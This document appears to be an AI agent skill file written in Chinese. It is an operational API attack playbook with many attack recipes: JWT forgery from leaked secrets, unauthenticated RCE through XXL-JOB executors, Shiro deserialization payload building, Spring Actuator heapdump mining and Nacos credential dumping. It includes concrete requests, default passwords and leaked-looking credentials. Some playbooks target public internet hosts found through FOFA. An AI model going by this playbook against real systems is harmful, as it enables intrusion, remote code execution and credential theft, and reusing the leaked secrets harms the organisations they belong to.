---
name: api-attack-playbooks
description: "指纹已识别但不知从哪下手时用的 API 攻击手册:FastAPI openapi 六连、XXL-JOB 三板斧、JWT 伪造与跨平台复用、Nacos 未授权、Spring Actuator、若依/SpringBlade/pigx 登录链等 19 套实测打法。当目标是 uvicorn/XXL-JOB/RuoYi/Next.js/Angular 等已知框架时加载。"
---

# SKILL: API Attack Playbooks

> 触发: 已确认目标框架 (FastAPI/uvicorn、XXL-JOB、Flask+Vue、Spring Boot) 后,
> 按对应打法推进, 不再临场摸索。
> 来源: 2026-08-04 <IP> 靶场 — 3 flag + 1 RCE + 6 系统批量泄露, 全端口覆盖。
> 前置: 浏览器/API 面发现用 `chrome-hack` skill (本 skill 是它的"发现后怎么打"补充)。


## 何时使用

- 指纹已识别(uvicorn/FastAPI、XXL-JOB、RuoYi、SpringBlade、pigx、Nacos、Next.js、Angular…),要找对应打法
- 已有 API 面但不知从哪测起,需要按优先级过一遍打法清单
- 多目标批量分诊,需要"先打哪一个"的依据

**不适用**: 还没发现 API 面时,先用 `chrome-hack` 把接口挖出来。

**执行顺序**: `打法 0(前置)` 与 `P0 通用` 永远先跑;批量场景叠加「广目标作战纪律」。

## P0 通用: 用户情报先行 (漏扫兜底)

- 开打前主动问: 有无目标主机访问权限? netstat/服务清单? 已知凭据/弱口令?
- 实战: fscan 漏掉 9101-9106/9201-9206 共 12 个容器端口, 用户 netstat 一贴全补上
- 兜底: fscan 只扫默认端口表 → 补一轮全端口 TCP 探测 (或靠主机 netstat)
- 内网靶场常多容器: 910x=Vue 前端 / 920x=FastAPI 后端 成对出现

## 打法 0(前置, P0.5): JWT secret 跨平台复用 — 多应用共存时第一轮就试

> 2026-08-09 <IP> 教训: 9203 白跑 5 轮弱口令才想起打本打法, 其实 8001 DAM
> 的 swagger 第一步就该拉——DAM 的 secret 与 9203 共享, 伪造 JWT 直接绕过 9203 认证。

**触发**: 目标有多个 Web 应用共存(容器靶场/微服务群/多端口多平台), 或已确认一个
Spring Boot 应用泄露了 JWT secret。

```
1. 全端口找 swagger/debug 泄露源: GET /swagger-ui.html、/api/debug/config、/v2/api-docs
   (常未授权返回 {"jwt_secret":"...", "paths":{...}, "preview_token":"..."})
2. 拿到的每个 secret → HS256 伪造 {"sub":"admin","role":"admin","exp":now+3600}
3. 用伪造 token 带 Authorization: Bearer 试**所有**其他平台的受保护接口
   (先试 /api/users /api/admin/* /api/order/list 这类)
4. 判定: 无 token 对照 401 / 有 token 200 = 跨平台 secret 复用确认(横向漏洞)
5. secret 不通用也别灰心 — 每个应用单独找自己的 swagger/debug(各服务独立)
```

**关键细节**:
- ⚠️ 同靶场不同服务 secret **可能通用也可能不通用**(8001→9203 通用; 8005 ECMall 用
  独立 secret ecommerce_jwt_secret_2024) — 两种都试, 用「无 token 401 / 有 token 200」判定
- 泄漏源不只 swagger: /api/debug/config、前端 api.js 里硬编码、/api/public/info 的 swagger 字段
- 伪造 role 只填 admin 常够; role=administrator/superadmin 可能 403, 逐个试
- 实测: DAM secret(dam_platform_jwt_2024_hardcoded) → 9203 /api/users 200 全量用户;
  8005 隐藏接口还顺带泄露自己的 secret(ecommerce_jwt_secret_2024) — 每个系统都要翻

## 打法 1: FastAPI/uvicorn 六连 (920x 实测 6/6 全命中)

```
1. GET /openapi.json        ← P0 最高价值, 一次拿全量 API + 参数 schema
2. /docs /redoc             ← 确认是 FastAPI
3. 拉 components/schemas    ← 看 RegisterReq/LoginReq 字段 (找 role/权限字段)
4. 未授权探测全部 GET 接口  ← 常全开 (customers/users/files/config...)
5. 注册接口塞 role=admin    ← 提权 (9206 实测: role=admin 直接返回 admin token)
6. 备份/下载/导出接口       ← /api/backups/download/{f}, /nas/download, /export
   → 任意文件名常返回固定 gzip 内容 (数据库导出: 用户哈希+业务数据)
```

**openapi 被 SPA 壳/泛解析挡住时的字段反推法 (2026-08-09 <客户公司>实测)**:
- nginx 泛解析时 /openapi.json /docs /redoc 全返回 index.html(SPA 壳) → 六连第 1 步失效
- 替代: 对目标 POST 接口发**空 body `{}`** → FastAPI 返回 422 + detail 列出全部必填字段
  (`{"detail":[{"type":"missing","loc":["body","connection_id"],...},...]}`) — 等于免注册拿参数 schema
- **422 = 接口无认证可达**的信号(请求未被 401 中间件拦, 已走到参数校验层); 对照 401 = 有中间件保护
- 拿到字段后填任意值试跑: 有的字段后端不做存在性校验(<客户公司> connection_id 填 '1'/'test'/'0' 任意值
  都 200 创建容器) — 先随便填, 别花时间猜真实值
- 405 Method Not Allowed = 路由存在但方法不对: 换 GET/POST 各试一遍
  (<客户公司> desktop/engine POST 405 → GET 200 泄露引擎指纹, 路由只读但无鉴权)
- 登录接口同理: 空 body 422 报 login_name/password 字段 → 直接照着爆破

**常伴泄露** (openapi 全开时顺手测):
- `/api/system/config` → NAS 凭据 + DB 凭据 (host/user/pass 明文)
- `/api/users` → 明文密码
- `/api/config` → LLM API key / 内网地址
- 凭据链: NAS 凭据 → 配置文件 → DB 凭据 (9202 实测三层)
- NAS 认证常是 query 参数: `/nas/files?username=X&password=Y` (Basic auth 反而失败)
- 下载含路径的文件: 用 basename 不带目录, 或双重 URL 编码

**FastAPI 登录格式试错 — JSON 422 ≠ 接口不存在 (2026-08-10 <IP> 实测)**:
- 前端 JS 挖出登录路径后, 先试 JSON body `{}` → 422 missing username/password = **接口存在但收 form**
  (FastAPI OAuth2PasswordRequestForm 用 x-www-form-urlencoded, 不是 JSON!)
- 换 `application/x-www-form-urlencoded` → 200 access_token = 命中 (<IP> admin/admin123 弱口令即此拿下)
- 422 detail 的 loc 字段 (body.username / query.xxx / path.user_id) 直接告诉你要什么参数; 422 本身就是无鉴权信号
- **弱口令 → token → IDOR 枚举**: /users/me 拿自身 id → /users/{id} 顺序枚举
  (<IP>: id=1 user_0355/15397190355 手机号 PII 全出) → 3 用户小站也值一个 high
- **前端 JS 字面量 API 0 命中时**: API 常是 `baseURL + 变量路径` 拼接 — 搜 `.post|get|put|delete(` 调用
  模式的路径参数 (`/login`、`/send-code`、`/register`、`/users/me`), 别只看 `/api/xxx` 字面量

**RSA 加密登录指纹**: 登录响应 `"Padding error in decryption"` / "解密失败" = 后端 RSA 解密密码,
需要前端 JS 里硬编码的公钥本地加密 (若依 RSA 变体/自研 AES+RSA 双加密, <IP> AIoT 实测) →
先从前端 chunk 提公钥 (jsencrypt/JSEncrypt/encryptLong 特征), 提不到或叠加验证码墙 → 按 OCR 铁律止损

**⚠️ RSA 加密登录最优解: 复用页面自身 axios, 免手动加密 (2026-08-12 TP-LINK TUMS 实测, 优先于提公钥)**:
前端拦截器会在请求发出前自动 RSA 加密指定端点, 直接调 `window[组件名].default.Utils.data.tumsAxios.post(url, body, cb, errCb)`
即可让拦截器替你加密 — 比"提公钥+本地 JSEncrypt 复刻"省一个数量级, 且不碰 CORS (同页同源)。
```
1. 定位组件: window['tums-components'].default.Utils.data.tumsAxios (Vue 组件库常挂 window)
   (兜底: 从页面 JS 找 axios 实例名: 正则 `tumsAxios|axios` + 看它 post 的回调签名 (data)=>... (err,msg)=>...)
2. ⚠️ 必须先取密钥写 localStorage: 调 /tums/account/v1/getEncryptKeyForLogin {} → 成功回调里
   localStorage.setItem('loginKeyId', ...) + setItem('loginAuthKey', ...) + setItem('encrypt','allow')
   —— 不写 localStorage 直接登录 → InvalidAsn1Error: encoding too long (公钥没读到)
3. 再调 ax.post('/tums/account/v2/login', {username, password}, cb, errCb) → 拦截器自动 RSA 加密
4. 错误码语义 (TUMS 实测): -82402 "user relogin" = 未加密被拦 (别当账号问题);
   -80100 "username or password error" = 加密流程对, 纯口令错 (此时才进弱口令面);
   -80127 "user not approved" = 注册成功但需管理员审核 (账号创建可达, 登录不可达)
5. 防爆破: 2 次口令错 → 强制验证码 (错误次数超过限定值) → 爆破面关闭, 如实止损
```
- 注册接口同套路: registerUser 未授权可调 (error_code:0 创建成功) 但登录被审核闸门挡 →
  严重度按 **medium** (资源滥用/待审核账号堆), 不是 critical — 必须验证"注册后能否直接登录"再定级
- 用户存在性探测: checkForUserFirstLogin {username:'admin'} → {firstLogin:false} = 账号存在且已配置

**⚠️ 登录成功 ≠ 后端有鉴权 — 弱口令验证必做"无会话直测"对照 (2026-08-09 写字楼租赁 <IP>:8080 实测)**:
- 拿到登录会话后, **必须再对同一批数据接口做无会话直测**: 不带任何 cookie/token 直接 GET。
  若照样 200 返回全量数据, 说明登录墙是**前端校验/摆设**(业务系统常犯: FastAPI 路由不挂
  Depends 鉴权, 登录接口只是返回 success 给前端跳转用)
- 实测: chenyi/Ac123456 登录 200 admin, 但无会话直取 /api/users = 3 用户**明文密码**、
  /api/contracts = 租户姓名/手机号/月租、/api/sync/full = 全量导出 → 真实漏洞是
  **critical 未授权访问**, 弱口令只是其中一条途径
- 落库写法: 未授权访问单独建 **critical** vuln + 弱口令单独建 high vuln, 两条都落, 别只记弱口令
- 登录接口字段名不猜: openapi.json 里 /api/login requestBody schema, 或对 SPA 内联 JS
  正则 `(/api/[A-Za-z0-9_/\-\.]*)` 扫 HTML — element-plus 单页应用常把全部 /api/* 路径
  直接内联在 index.html, 一次正则全出 (无 `${API_BASE}` 拼接坑时, 打法 5b 是拼接坑场景)

## 打法 2: XXL-JOB 三板斧 (默认口令 → RCE → 内网)

```
1. POST /login admin/123456 → XXL_JOB_LOGIN_IDENTITY cookie
2. jobinfo 列表 → 改 GLUE 源码 → 触发 → 读日志 = root RCE
3. RCE 后内网: /etc/hosts, ip route, /dev/tcp 扫 172.19.x.x 段
```

**只读侦察变体 (验证面不动手, 2026-08-09 <IP>:9004 实测)**: 当授权仅覆盖
只读验证、或先确认调度中心面再决定主动利用时, 走非破坏性模式:
```
1. 指纹确认: GET / 或 /xxl-job-admin/ → XXL-JOB 页面特征/版本 (路径前缀可能是
   /xxl-job-admin/ 也可能是根路径, 两种都试)
2. 默认口令 ≤5 组止损: POST /xxl-job-admin/login form (字段 userName/password,
   非 JSON!) → 命中返回 code=200 + 会话 cookie; 未命中如实收口, 不爆破
   (admin/123456, admin/12345678 是最高频前两组)
3. 登录成功 → 只读枚举: /xxl-job-admin/jobgroup/pageList (执行器列表:
   地址/端口/注册方式) + /xxl-job-admin/jobinfo/pageList (任务列表,
   jobGroup=1&triggerStatus=-1) — 记录执行器可达性仅登记不触达
4. accessToken 空值校验: 无 token 直接 GET 调度中心接口行为对照
纪律: 禁 trigger / jobcode/save / executor /run / kill — 触发任务 = 真实副作用
落库: 默认口令命中+执行器地址清单 → high (调度中心接管面), 与 RCE 链分开记录
```

**关键细节** (实测踩坑):
- GLUE 源码保存走 `/jobcode/save` (id+glueSource+glueRemark) — `/jobinfo/update` 不会更新 GLUE 源码
- 触发: POST `/jobinfo/trigger` {id}
- 读输出: POST `/joblog/logDetailCat` 需 `executorAddress` + `triggerTime`(**epoch 毫秒**, 不是 ISO 串) + `logId` + `fromLineNum`
- 日志分页: POST `/joblog/pageList` 拿最新 logId/triggerTime
- 任务列表常残留攻击者痕迹 (glueRemark=pwnd!, 爆破脚本在 /tmp) — 是内网拓扑线索, 不是 flag
- 执行器容器常无 python3/javac/xxd, 有 perl+openssl — 写脚本前先 which
- **executor 未授权直打 /run (2026-08-09 <IP> 实测, 跳过 admin)**: 映射端口(如 9999)
  的 executor **无认证**即可执行: POST /run body={jobId, executorHandler:"", glueType:"GLUE_SHELL",
  glueSource:"#!/bin/bash\nid", logId:任意, logDateTime:0, ...} → {code:200};
  读结果 POST /log {logId, fromLineNum:1} → content.logContent。**无需 admin 口令**,
  比走 admin→jobcode/save→trigger 链更快 (实测 <IP>:9999 uid=0 root)。
- **executor /log 输出截断坑**: logContent 只返回前 ~15 行 (fromLineNum 分页), 命令输出长时
  后面看不到 — 把关键结果 echo 到脚本最前几行, 或 fromLineNum 翻页拉取

**批量公网现状 (2026-08-10 FOFA 9 目标实测, 防重复踩坑)**:
- FOFA `title="任务调度中心"` 1690 结果, 分诊 9 存活全需登录; 默认口令+28 口令全灭 = 公网
  XXL-JOB 管理员口令普遍已改强, 弱口令命中率远低于内网靶场
- jobinfo/user 接口未登录 302 跳 toLogin (非 401/403) — 判定鉴权看 302 而非状态码
- 执行器端口(CVE-2022-43183 /run 直打): 公网实例执行器端口常不映射(admin 内网注册), 或
  映射端口是其他服务(nginx/Java web) — 端口扫描后先 GET 看 banner 再决定打不打
- 结论: 公网 XXL-JOB 批量 = 低命中率, 登录爆破 ≤28 口令止损, 别恋战; 学习价值在单目标深打

## 打法 3: JWT 伪造 (硬编码 secret)

- secret 来源: `/swagger-ui.html` 返回的 swagger JSON、`/api/debug/config`、前端 JS
- HS256 伪造: `{"sub":"admin","role":"admin"}` + secret → Bearer → 管理接口 200
- ⚠️ 同靶场不同服务 secret **不通用** (DAM 的 secret 打不了 SafeChat) — 各服务单独找
- 未授权接口常先泄露 secret: `/api/debug/config` 200 → 再伪造 (两段式)

## 打法 4: 短信验证码 / OTP 泄露链

- 弱口令登录 → 内部消息接口 `/api/internal/message`、`/api/v1/sms/fallback` 明文返回 `code` 字段
- 用泄露的验证码走 sms-login 拿新 token → 管理接口
- 爆破前**必须验证位数** (4/6/8/字母数字) — 教训: 假设 4 位白跑 112,200 次 (11 轮) 才发现是 6 位
- 验证无锁定/无消耗限制后才值得爆破; 爆破一律子 agent 后台 + 20 分钟硬超时

## 打法 5: 前端 JS 注释/硬编码里的隐藏接口

- `api.js` 注释: `/* hidden admin: /admin/v2/dashboard?debug=1 */` → 直连常直接返回 admin_token + flag
- 硬编码 `X-API-Key` 是前端调用凭证, 带上后未授权接口可直通
- 隐藏接口常带 debug 参数开关: 无 `?debug=1` 403, 有则 200 (对比测试)

## 打法 5b: 前端内联 JS API 面提取 — `${API_BASE}` 模板字符串坑 (2026-08-09 宠物医院后台实测)

**触发**: babel-standalone/内联 JS 单文件 SPA(execute_code+urllib 受限场景, 无浏览器), 需从 JS 提取完整 API 面。

- **坑: API 路径常以 `${API_BASE}` 前缀模板拼接** (`const API_BASE=''; axios.get(\`${API_BASE}/api/files\`)`) — 标准 `["'\`](/api/...)` 正则 **0 命中**(实测, 需回读 JS 排查)
- 正确流程: ① **先** `re.finditer('api', js, re.I)` 看上下文确认拼接方式, 再写正则; ② 宽松匹配 `(["\']|`)[^"\']*?/api/[^"\'`\s?#]{1,160}` + 裸路径 `(?<![\w$])/api/...`; ③ **归一化 `${var}`→`{id}`** 得 `/api/files/download/{id}`; ④ 同步扫 `axios\.(get|post|put|delete|patch)\(` + `new EventSource(` → method+path 完整清单(10 接口一次全出)
- **HTTP 方法以前端代码为准, 别信任务书/经验假设**: 任务书写 "nas/test POST", 前端实为 `axios.get(...,{params})` GET+query(NAS 类接口 GET+query 是常态, 呼应打法 3)
- 前端零认证判定: 全文检索 `token|Authorization|localStorage|sessionStorage` 全 0 hits = 无登录墙直开即后台, 不必开浏览器验证

## 后端存活判定 (execute_code 批量探测)

- **502 / 连接异常(None)= 后端死; 200/404/400/405/500 = 后端活** — GET 得 404 往往是 **POST-only 路由存在**, 恰是存活证据
- 状态漂移: 历史报告全 502 → 今日部分存活是常态(单点故障修复/恢复), **复核必须重探**, 不可引用旧报告结论
- 未授权写接口无害实证: DELETE 不存在的文件名返回"删除成功" = 任意删除实证且零副作用; 执行类接口(POST /api/scheduler/run)超时即停不重试, 避免触发真实任务
- 前端见 `system/config` 字样 → 首选未授权 GET(实测 /api/system/config 无认证返回 NAS host/username/password/basePath/folderStructure 明文, 凭据链起点)

**NAS(群晖)识别与登录验证速查**: 见 `references/synology-dsm-recon.md`

## 打法 6: Spring Boot Actuator 全端点 (2026-08-09 <IP>:8080 实测)

**触发**: 确认 Spring Boot (actuator 端点 / 404 含 Whitelabel / 报错堆栈 Spring)。

**⚠️ MyBatis-Plus 分页参数坑 (2026-08-09 exam.api.thgykj.com 实测)**: Spring Boot + MyBatis-Plus
(swagger 定义形如 `分页参数«XX»`/`IPage«XX»` 响应, 必填 current+size) 的分页/列表接口 body
参数是 `{current, size, params:{...}}`, **不是** pageNum/pageSize — 传 pageNum/pageSize 后端
参数校验不过直接 500 (IPage 风格: 响应 data.records + data.total)。swagger 里 `分页参数«...»`
必填字段表直接告诉你参数名, 照抄即可; 明细接口(详情)常是 `{id}` (主键通用请求类)。

```
1. GET /actuator           ← 看暴露了哪些端点 (management.endpoints.web.exposure.include=* 时全开)
2. /actuator/mappings      ← 全路由映射 (业务路由清单, 比 fuzz 全)
3. /actuator/env           ← 环境变量+配置 (systemProperties/数据源/凭据)
4. /actuator/beans         ← bean 清单 (类名=技术栈指纹)
5. /actuator/heapdump      ← JVM 内存 dump (常 20-30MB, 可提 shiro key/凭据/内存数据)
```

**heapdump 分析链** (实测):
- 容器内常无 strings (busybox/alpine) → `docker cp 容器:/tmp/xxx /tmp/` 到宿主导出再 strings
- strings 直接 grep `rememberMe|cipherKey` 常只命中类名/方法名 (噪音), 不一定拿到 key
- **shiro key 正确姿势**: 反编译 jar 找配置 → 容器内 `app_extract/BOOT-INF/classes/com/.../config/ShiroConfig.class`
  → `javap -c -p -classpath /app_extract/BOOT-INF/classes <类名>` 看字节码
  → ShiroConfig 无 `setCipherKey`/rememberMeManager = **无自定义 key**
- **⚠️ Shiro ≥1.4.2 无默认 key (2026-08-12 <IP> 实测, 修正旧结论)**: 默认 kPH+bIxk5D2deZiIxcaaaA==
  只在 ≤1.4.1 有效; 1.4.2+ 构造器随机生成 key (cipherService.generateNewKey()), 只能从 heapdump 提取。
  用默认 key 加密 payload 发送 → 302 但命令不执行 = key 不对, 别当 payload 失败
- **CC6 在 commons-collections ≥3.2.2 被拦 (实测)**: InvokerTransformer 序列化被
  `org.apache.commons.collections.enableUnsafeSerialization` 保护拦截 (UnsupportedOperationException)
  → 换 **CommonsBeanutils1** (BeanComparator + TemplatesImpl, 需 commons-beanutils jar, 不依赖 InvokerTransformer)
- **无 ysoserial 时容器内自造 payload (实测可行)**: base64 传 Java 源码进目标容器 (docker exec echo | base64 -d)
  → javac -cp 容器自带 commons-beanutils/commons-logging 编译 → 运行输出 base64 → 本机 AES-CBC 加密。
  CB1 构造必须 ysoserial 式: 先 `queue.add(new BigInteger("1"))` (comparator property="lowestSetBit"),
  再反射换 property="outputProperties" + queue 数组为 templates — 否则 add() 时立即触发 compare 崩溃;
  payload 写文件输出别打 stdout (beanutils DEBUG 日志刷屏会吞掉 base64)
- **rememberMe cookie ≤8KB** (Tomcat maxHttpHeaderSize) — 超了 HTTP 400; Evil.class 用 `javac -g:none`
  压缩, 目标序列化 <6KB
- **jhat OQL 提 key 速查**: 老版 OQL 不支持 group by/limit (报 "Expected ; but found group/limit");
  `select ... from X a where true` 可用, 用 GET `/oql/?query=<urlencode>` 提交 (POST body 解析坏:
  "Protocol error" + "Query 'OST'"); 类 not found = 该类零实例; 先用
  `select a from <应用自己的Controller> a where true` 确认 heapdump 是目标应用的
  (vuln_services/heapdump 二进制里有 shiro 字符串但零实例 = 不是 Shiro 应用的 dump)
- heapdump 中 base64 key 候选必须解码验长度: 24 字符候选可能解出 18 字节 ≠ 16 字节 AES key (AES.new 直接报错)
- 完整 CB1 生成器源码+命令序列: `references/shiro-rememberme-key-extraction-20260812.md`
  (⚠️ 链未完全打通: key 提取未成功, 已验证部分是 CC6 拦截/CB1 可生成/payload 加密发送/8KB 限制)
- **硬编码凭据提取**: 反编译 `MyRealm.class` 等, grep 字节码 `ldc` 后的 String 常量
  (实测: `username.equals("user")` + SimpleAuthenticationInfo(user, "password") → 硬编码 user/password)

## 打法 7: JWT 跨平台复用 — 原始实测记录(方法论已并入「打法 0 前置」, 原始记录保留在此)

**原始记录 (2026-08-09 8005→8006 实测)**: 一个平台登录拿 JWT → 带 `Authorization: Bearer` 试**所有**其他平台。
- 实测: 8005 极光登录 (admin/aurora2024) 拿 token → 8006 北斗 /api/devices 200 (200 台设备),
  无 token 对照 401 → 确认越权 (JWT 设计上共享 = 横向漏洞)
- 注意与「打法 0(前置)」互补: 有的环境各服务 secret 独立 (不通用), 有的设计共享 (通用) — 两种都试,
  用「无 token 对照 401 / 有 token 200」判定, 不猜
- 多端口多平台分诊: 先全端口抓 title 找「API 端点速查/文档」类汇总页 (详见 chrome-hack 0.0a),
  一页拿全平台 API 地图, 再按图批量验证

## 打法 8: 容器编排/远程会话 API 无认证 (2026-08-09 <客户公司> AI 运维平台实测)

**触发**: 目标存在 web-browser/desktop/remote-desktop/session/engine 类接口
(浏览器隔离容器、远程桌面即服务类产品 — 运维/安全平台常带)。

```
1. 空 body POST 反推必填字段(见打法 1「SPA 壳」节), 填任意值试建
2. 创建成功常直接返回 RDP/VNC 凭据(rdp_user/rdp_password/vnc_host/vnc_port) → 凭据泄露 critical
   (<客户公司>: 每次创建随机 12 位密码, connection_id 任意值, 可无限创建 = 资源滥用)
3. 容器命名规律(secops-wb-<session_id>)暴露编排平台; 返回的内网 IP(172.18.0.x)
   = 容器网段, 是横向跳板面
4. 验证完立即 DELETE 同路径 /{id} 自清理(<客户公司>返回 {"message":"cleaned"}) — 不残留容器
5. 平台常是 401 中间件白名单制: pam/vault/files/users 受保护, 白名单外接口
   (web-browser/desktop)完全裸奔 — 逐一对照测, 白名单外最值钱
6. 登录口弱口令探测: 15 连发无锁定即继续, 响应体信息(「域密码错误」=账号存在)也是情报
```

## 打法 9: H5/业务系统 Cookie 会话认证链 (2026-08-09 隐患整改系统 <IP>:8085 实测)

**触发**: 登录接口返回 200 + `{"success":true,"user":{...}}` 但 **body 无 token 字段** —
大量 H5/门户/业务系统(隐患整改、巡检、OA 类)用 **Set-Cookie 会话**(Fernet/signed cookie)
而非 Bearer JWT; 按 JWT 思路找 token 会白折腾(带 Bearer 访问 → 401 "请先登录")。

```
1. 登录成功但 body 无 token → 看响应头 Set-Cookie, 取 name=value (例: safety-h5-session=Fe26.2*...)
2. 后续请求带 `Cookie: <name>=<value>` 头(不是 Authorization: Bearer)
3. 越权读全量前先探测分页: 默认页常只回 20 条, 逐个试 ?pageSize=500 / ?size=500 / ?pageNum=1&pageSize=500,
   看 total 字段确认全量 (实测: ?size=500 无效仍 20 条, ?pageSize=500 才 total=476 一页取全)
4. 只读越权边界确认: 带会话对写接口发**探测 payload**(PUT/POST 无意义字段如 {"__probe__":1})
   → 403 "无权限" = 权限校验存在, 越权限于**只读**; 用错误 payload 天然不污染数据
5. 照片等静态资源: 从越权数据里提取 URL, **无认证**直 GET 对照 (200 + image/jpeg = 未授权可读)
```

**关键细节**:
- ⚠️ Python urllib 坑: HTTPCookieProcessor 的 opener **只在同一个 opener 发出的请求间**存 cookie;
  若登录用裸 urlopen、后续用 opener, jar 是空的 → 直接从 Set-Cookie 头 `split(";")[0]` 提取,
  显式带 `Cookie:` 头最省事
- 复验数据量会增长: 历史报告 427 条 → 本次 476 条 = **未修复且业务在用**, 别拿旧数量当现状
- 静态资源首请求超时 (-1) 先**重试一次**再判结果, 网络波动 ≠ 未授权失效
- 写操作 403 恰好证明越权是只读 — 这是边界结论, 落库时写明"写操作 403, 越权限于只读"

## 打法 10: ThinkPHP 5 模块化 API 发现与验证 (2026-08-09 共享设备SaaS <客户域名> 实测)

**触发**: 错误响应含 `"msg":"module not exists:xxx"` + `"file":".../thinkphp/library/think/App.php"` (TP5 特征, 同时泄露网站根目录绝对路径)。

**核心认知**: 单段路径 `/xxx` 在 TP5 里被当**模块名**解析 ("module not exists:xxx" 说明该段不是模块) — 按 `/api/...`、`/login` 之类猜路径必全灭。真实接口形态 = `/index.php?s=/<模块>/<控制器>/<方法>` 或 `/index.php/<模块>/<控制器>/<方法>`。

**错误差分指纹 (免字典枚举模块)**: 用 `s=/模块/控制器/方法` 三明治探测, 按错误类型分类:
- `module not exists:<段>` = 该段不是模块 → 换
- `not function action` (自定义 code:-1) = **模块+控制器存在但无此方法** (指纹: index 模块 Index 控制器存在)
- `controller not exists:app\<模块>\controller\<控制器>` = 模块存在、控制器缺失 → **直接暴露真实模块名清单**
- `invalid request:<路径>` (Route.php) = 自定义路由规则拦截 → 有路由配置
- 报错路径 `application/{模块}/controller/` = 模块名直接可读
- 大小写敏感: `/admin/Index/index` 正常跳转 vs `/admin/login/index` invalid-request → 控制器类名首字母大写

**最优先路径: 前端 JS 提取真实接口 (别猜)**: 管理后台 Vue SPA 的 app.js 正则扫 `["'\`](/xxxapi/[A-Za-z0-9_/\-.]{2,120})["'\`]` 一次全出 (实测 6 接口: /agentapi/login、/agentapi/my_user_info、/agentapi/ucenter/my_device_type、/agentapi/log/add_record、/commonapi/get_platform_config、/commonapi/register/check_captche)。**模块名常带业务后缀** (commonapi/agentapi/userapi/adminapi) — 字典里没有这种名, 必须靠 JS 提取, 猜是浪费时间。

**登录接口验证**:
- POST JSON 空 body `{}` → "用户名必填" 反推字段名 (username/password)
- 弱口令 10 组 + 同账号连发 5+ 次, 响应一致、无锁定/无验证码/无 Set-Cookie = 无锁定链成立 (实测 15 连发全一致)

**配套**: 复验前端先枚举 Host 头再判下线 (见复验纪律 4b); 落库 pentrack 显式 project_id 铁律不变。

## 打法 11: Gin-Vue-Admin (gva) 登录链路 — 指纹与验证码闸门 (2026-08-09 <IP>:8081 实测)

**触发**: Vue SPA 管理后台疑似 gin-vue-admin (开源后台框架, 默认口令 admin/admin123 常见于报告)。

**指纹确认 (JS bundle 三连, 不必开浏览器)**:
- bundle 注释含 `Build based on gin-vue-admin` (Vite 构建, 文件形如 assets/index.<hash>.js, 常 1MB+)
- axios `baseURL:"/api"` 硬编码 (正则 `baseURL[^,;]{0,80}` 秒出)
- **接口组是 `/base/...` `/user/...`, 不是 `/api/login`!** 登录 = `POST /api/base/login` JSON {username,password},
  成功判定 `code===0` (data.user + data.token, 前端存 localStorage); 其他: `/base/captcha`(POST)、
  `/user/getUserInfo`、`/user/admin_register`、`/user/changePassword`
- 前端配置常残留默认后端端口 8888 (如 `http://<ip>:8888/uploads/file/log.png`) — 现网反代端口另配, 别拿它当登录端口

**验证码闸门 (关键, 新版 gva 服务端强制)**:
- 无 captcha 登录 → `{"code":7,"msg":"Captcha值不能为空","data":{}}` — 所有弱口令**全部同样报错, 密码根本没被校验**
- `POST /api/base/captcha` → `{"code":0,"data":{"captchaId":"...","picPath":"data:image/png;base64,..."}}` = 闸门真实有效
- 带假 captcha 登录 → `{"code":7,"msg":"验证码错误"}` = 验证码在密码校验**之前**服务端强校验 (顺序可证)
- **处置: 弱口令链直接止损** — 不绕过验证码深爆破, 如实落库 "弱口令未命中+无锁定+验证码强制拦截"。
  这解释了历史报告里 gva "爆破止损" 记录的真因 (不是运气, 是闸门)。后续方向 = 验证码识别+低频率 或业务逻辑, 不是口令爆破
- 无锁定观察: 10 连发无 429/无锁定提示 (验证码本身就是闸门, 不再需要锁定)

**落库形态**: 弱口令未命中 → vuln severity=**info** (无实际利用面, 别升 high/critical); fact 两条
(fingerprint + auth 结论); 攻击链 2 节点(入口→验证链)+1 边 step。完整请求/响应样例见
`references/gin-vue-admin-login-chain-case.md`。

## 打法 12: Nacos 未授权 → 默认口令 → 配置凭据 dump (2026-08-09 FOFA 练手实测)

**触发**: 目标开放 8848 (FOFA `app="Nacos" && port="8848"` 命中), 或任何 Nacos 控制台。

```
1. 未授权用户列表 (CVE-2021-29441 变体, 实测 3/11 实例命中):
   GET /nacos/v1/auth/users?pageNo=1&pageSize=9&search=accurate
   → 200 {totalCount, pageItems:[{username, password:"$2a$10$..."}]} = 漏洞实锤
   ⚠️ 必须带 search=accurate 参数! 不带返回 500 "Parameter conditions" 参数错误
   ⚠️ 403 "user not found!" = 有鉴权但接口存在; 410 Gone = 版本限制
2. 默认口令登录: POST /nacos/v1/auth/login  (Content-Type: x-www-form-urlencoded)
   body: username=nacos&password=nacos → {accessToken:"eyJ..."} = 控制台拿下
   (实测 2/3 未授权实例 nacos/nacos 直接登录成功)
3. 控制台权限验证: GET /nacos/v1/console/namespaces + /nacos/v1/cs/configs?search=accurate&pageNo=1&pageSize=20&tenant=<ns>
   (accessToken 作为 query 参数 ?accessToken=xxx 携带, 不是 header!)
4. 配置凭据 dump: 对每个命名空间翻配置列表, pageItems[].content 里全是 yml
   → JDBC url/username/password、Redis host/password、RabbitMQ、MinIO access-key 明文
   (实测: franchisors-adm-api-uat.yml 泄露阿里云 Redis + 内网 MySQL 凭据;
    JVS 平台 application.yml 泄露 root/Jvs@2026_SecureRoot99 + 测试/生产密码复用)
5. 凭据利用边界: 泄露的 DB/Redis 常非公网可达(内网/白名单) — 如实记录"留待内网横向",
   不谎报"可直连"
```

**关键细节**:
- 未授权用户列表 ≠ 能登录: <IP> 泄露 41 用户但登录全 403 (有额外保护) — 分开记录
- **配置列表接口参数坑 (2026-08-10 pigx 实例实测)**: `/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=30&tenant=` 返回 500;
  **search=blur 才正常** (dataId/group 留空) → 200 {totalCount, pageItems:[{dataId, group, content}]}。
  用户列表接口 (`/auth/users`) 相反必须 search=accurate — 两个接口参数语义不同, 别混用
- **pigx 微服务变体 (Nacos 配置 dump 后的利用链, 2026-08-10 <客户公司>实测)**: 配置 yml 常泄露
  jasypt 根密码 (如 `pigx`, PBEWithMD5AndDES) + encode-key (可解密全部 ENC() 密文)、MySQL root/密码
  (manager-*-dev.yml 的 MYSQL_PWD)、Redis 密码、OSS/MinIO AK/SK、Spring Security 配置账号。
  验证三件套实测: MySQL root 公网直连成功 (critical)、Redis AUTH OK (high)、OSS AK 返回
  InvalidAccessKeyId=已吊销 (如实记录失效)。同机业务系统面: `/admin/tenant/list` 未授权租户列表、
  sys_user 表 bcrypt 哈希可批量校验常见密码 — 详见打法 18 与 references/range-nacos-pigx-customer-20260810.md
- bcrypt hash 泄露本身是 high, 能登录控制台是 critical, 配置凭据再 dump 是第二个 critical — 分层落库
